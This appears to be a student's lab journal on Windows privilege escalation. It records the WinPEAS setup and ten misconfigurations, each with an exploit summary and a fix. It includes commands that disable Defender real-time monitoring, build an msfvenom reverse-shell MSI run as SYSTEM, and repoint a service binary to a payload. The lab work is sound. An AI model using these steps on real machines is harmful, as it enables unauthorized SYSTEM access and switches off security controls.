## Task 1
**Screenshot of WinPEAS banner and initial execution**<br>
<img width="718" height="438" alt="{2BCED74F-F370-4100-B2A0-FD9A7BB89648}" src="https://github.com/user-attachments/assets/3b225e17-d423-42fc-9dbc-c95ccd7df0c5" /><br>
**Screenshot of the color-coded output summary**<br>
<img width="454" height="88" alt="{29D8F903-5EF7-4A89-82B6-D1E4C5053597}" src="https://github.com/user-attachments/assets/e3e0843f-7039-4285-bf3d-ab956fa6aa28" /><br>
**Output file saved as winpeas_output_[yourname].txt**<br>
<img width="741" height="152" alt="{2992123A-DD69-4C27-942A-DC765E67A52D}" src="https://github.com/user-attachments/assets/da73b336-d9c9-42c1-8748-fb8825dfd456" />

**Document the command(s) used to run WinPEAS in your Tech Journal**<br>
I could not download winPEAS.ps1 on windows because it kept flagging it as a virus so I used my kali machine to download it instead.<br>
To get it to my windows machine I opened a connection on port 8000 and curled it from my windows machine.<br>
**Commands:**<br>
ON KALI:
* python3 -m http.server 8000 (starts a connection)<br> 

ON WIN: 
* Set-MpPreference -DisableRealtimeMonitoring $true (allows winPEAS.ps1 to download)<br>
* curl.exe http://10.0.17.39:8000/winPEAS.ps1 -o winPEAS.ps1 (connects and downloads winPEAS.ps1)<br>
* Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser<br>
* .\winPEAS.ps1 | Tee-Object -FilePath winpeas_output_[name].txt

### Questions to Answer:<br>
**What hash algorithm does WinPEAS use for verification? What is the file hash?**<br>
* Algorithm: SHA256<br>
* File hash: 20122bf2bb2ec53bf6d5b83d55bc8aad23eeda3c78c8223be3805566aea5cb42<br>

**What does the RED/YELLOW/GREEN color coding indicate?**<br>
* RED: Special privileges or a misconfiguration
* YELLOW: Links
* GREEN: Protection is enabled

**How long did the full scan take? What factors affect scan duration?**<br>
A while, it would be affected by hardware and the scope of the scan.<br>

**Notes:**<br>
General info:<br>
Kali IP: 10.0.17.39<br>
Windows IP: 10.0.17.56<br>

## Task 2
**1. Document the bypass method.**<br>
* Gave Bypass to CurrentUser only because it has a minimal footprint.<br>

**2. Document the 10 vulnerabilities to explain how it elevates privileges. This should explain what specific weakness is being exploited.**<br>
**3. Provide links to  resources that show how to exploit the vulnerabilities.**<br>
**4. Write a short summary on how to exploit each vulnerability.**<br>
**5. Write a short summary on how to fix each vulnerability.**<br>

[[10 vulnerabilities]]:
**1. Unquoted service path - VulnSvc.<br>**

[Resource](https://angelica.gitbook.io/hacktricks/windows-hardening/windows-local-privilege-escalation)<br>
* Windows parses unquoted paths with spaces token-by-token, trying each break point as a possible executable.<br>

Exploit:<br>
* If path is C:\Program Files\Vulnerable Service.exe (unquoted, contains spaces), Windows tries C:\Program.exe, then C:\Program Files\Vulnerable.exe, etc. before the real target. Drop a malicious exe at the first writable breakpoint, name it to match, and restart the service (sc start VulnSvc or reboot). It then runs with the service's privileges.<br>

Fix:<br>
* Always put path in quotes.

**2. AlwaysInstallElevated - HKLM + HKCU<br>**

[Resource](https://attack.mitre.org/techniques/T1548/002/)<br>
* Registry policy makes ALL .msi installs run as SYSTEM regardless of user privilege<br>

Exploit:<br>
* When both HKLM and HKCU\...\Installer\AlwaysInstallElevated are set to 1, any .msi package installs with SYSTEM rights no matter who runs it. Build a malicious MSI with msfvenom -p windows/meterpreter/reverse_tcp -f msi -o evil.msi and run msiexec /quiet /qn /i evil.msi.<br>

Fix:<br>
* Delete or set both registry values to 0.<br>

**3. Weak service permissions - RegSvc<br>**

[Resource](url)<br>
* Any user can reconfigure the service's binary path via sc config<br>

Exploit:<br>
* Use sc.exe or accesschk.exe to check permissions; if the user has SERVICE_CHANGE_CONFIG, reconfigure the binary path directly: sc config WeakSvc binpath= "C:\payload.exe", then start it.<br>

Fix:<br>
* Restrict service ACLs so only Administrators/SYSTEM can reconfigure the service<br>

**4. Weak Registry Permissions - RegSvc<br>**

[Resource](https://medium.com/@kidnapshadow/windows-privilege-escalation-tryhackme-by-kidnapshadow-a4f0c2bbbf58)<br>
* Any user can write to the service's registry key, changing its ImagePath<br>

Exploit:<br>
* If the registry key HKLM\SYSTEM\CurrentControlSet\Services\RegSvc is writable by a normal user, modify its ImagePath value to point at a malicious binary, then restart the service.

Fix:<br>
* Tighten registry key ACLs so only SYSTEM/Administrators can write to service keys.<br>

**5. DLL Hijacking - DLLHijackSvc<br>**

[Resource](https://attack.mitre.org/techniques/T1574/001/)<br>
* Service loads DLLs from a directory writable by any user<br>

Exploit:<br>
* If a service loads DLLs from a directory writable by any user, drop a malicious DLL with the exact name/export signature it expects into that folder, then trigger the service to load it.<br>

Fix:<br>
* Lock down write permissions on directories in a service or app's DLL search path; use fully-qualified DLL loading (SafeDllSearchMode) where possible.<br>

**6. Missing Service Binary - MissingBinSvc<br>**

[Resource](https://www.ired.team/offensive-security/privilege-escalation/unquoted-service-paths)<br>
* Service points to a binary path that doesn't exist; anyone can drop one there<br>

Exploit:<br>
* The service's configured binary path points to a file that doesn't exist. If the containing folder is writable, place your own executable at that exact path/name, then start the service.<br>

Fix:<br>
* Remove orphaned service entries pointing to nonexistent binaries, or restrict write access to the target folder.<br>

**7. Writable PATH Directory<br>**

[Resource](https://attack.mitre.org/techniques/T1574/007/)<br>
* A directory earlier in system PATH than legitimate binaries is user-writable<br>

Exploit:<br>
* If a user-writable folder appears earlier in the system PATH than the legitimate binary's real folder, and a privileged process/scheduled task calls a program by name (not full path), drop a same-named malicious exe in the writable directory so it executes first.<br>

Fix:<br>
* Remove user-writable directories from the system PATH; ensure privileged processes call binaries by fully qualified path.<br>

**8. Startup Folder Permissions<br>**

[Resource](https://attack.mitre.org/techniques/T1547/001/)<br>

* All users can write to a folder whose contents auto-run at login<br>

Exploit:<br>
* If the all-users Startup folder is writable, drop a malicious executable there. It will run automatically at the next login of any user, including admins.<br>

Fix:<br>
* Restrict write access on C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp to Administrators only.<br>

**9. Unattend.xml with Credentials<br>**

[Resource](https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/AnswerFiles.md)<br>
* Deployment file left on disk with plaintext admin credentials<br>

Exploit:<br>
* Deployment answer files (Unattend.xml, sysprep.inf, etc.) sometimes retain plaintext or Base64-encoded local/admin credentials used during OS provisioning. Search C:\Windows\Panther\ and similar locations, decode if needed, and use the credentials directly (runas or PsExec).<br>

Fix:<br>
* Delete unattend/sysprep files after deployment completes; never leave provisioning credentials on disk.<br>

**10. Scheduled Task - VulnScheduledTask<br>**

[Resource](https://attack.mitre.org/techniques/T1053/005/)<br>
* Task runs elevated but points to an unquoted/user-writable binary path<br>

Exploit:<br>
* If a scheduled task runs with elevated privileges but its target binary path is unquoted, missing, or in a writable location, apply the same technique as #1 or #6, plant your executable so the task launches it instead.<br>

Fix:<br>
* Quote task action paths, verify target binaries exist and are in protected directories, and audit schtasks /query /fo LIST /v output for privilege/path mismatches.<br>

## Task 3 - WinPEAS not working

## Task 4
